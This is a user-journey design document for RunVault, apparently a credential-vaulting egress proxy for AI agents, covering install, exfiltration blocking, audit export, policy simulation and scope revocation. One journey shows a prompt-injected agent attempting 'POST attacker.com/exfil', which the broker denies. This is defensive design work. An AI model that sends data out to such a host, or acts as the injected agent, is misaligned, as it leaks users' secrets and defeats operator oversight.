# USER_JOURNEYS.md — RunVault

Personas: **Platform engineer** (ships agent workloads), **Security lead**
(audits egress), **Auditor** (external/compliance, read-only).

## J1 — First brokered call (activation)

1. `brew/curl install runvault` → `runvault init` (tenant CA generated)
2. `runvault vault init && vault set github_ro`
3. Write `policy.yaml`: `vault://github_ro → api.github.com`
4. `runvault proxy --policy policy.yaml`
5. Agent env: `HTTPS_PROXY`, `SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`,
   `NODE_EXTRA_CA_CERTS` (init prints these)
6. `runvault doctor` → all PASS → first receipt in console `/live`

**Success metric:** doctor all-PASS within 10 min of install.
**Risk:** agents ignoring proxy env → doctor detects, docs state limit.

## J2 — Block an exfil attempt (core moat moment)

1. Prompt-injected agent tries `POST attacker.com/exfil`
2. Broker evaluates policy → origin unbound → DENY
3. Receipt written: `deny`, reason `origin not bound`
4. Operator sees deny row in `/live`; optional alert on deny burst
5. `runvault logs --follow` or console shows redacted detail

**Design requirement:** deny is loud but calm — red verdict, clear
reason, one-click "view receipt" and "simulate this request."

## J3 — Audit export (trust/compliance)

1. Auditor opens `/receipts`, filters verdict=deny, date range
2. Exports `tape.jsonl`
3. `runvault receipt verify` → `chain VALID`
4. Proof artifact attachable to compliance review

## J4 — Policy change with simulation (safe rollout)

1. Operator edits `scopes.yaml` in `/policy`
2. `simulate` dry-runs recorded requests against draft policy
3. Diff of verdicts shown before save
4. Save → policy version bumps; receipts record policy version

## J5 — Scope lifecycle (grant → expire → revoke)

1. Admin grants `vault://npm_publish` with expiry
2. Warn surfaces at T-48h (badge + notification)
3. Revoke → confirm dialog names scope + blast radius ("in-flight
   completes; new requests deny immediately")
4. Receipt trail shows GRANTED→ACTIVE→REVOKED transitions

## J6 — Offboarding / data export

Admin deletes org → vault keys destroyed, tape export offered first,
CA + `~/.runvault` cleanup documented. Cancel flow mirrors pricing page.
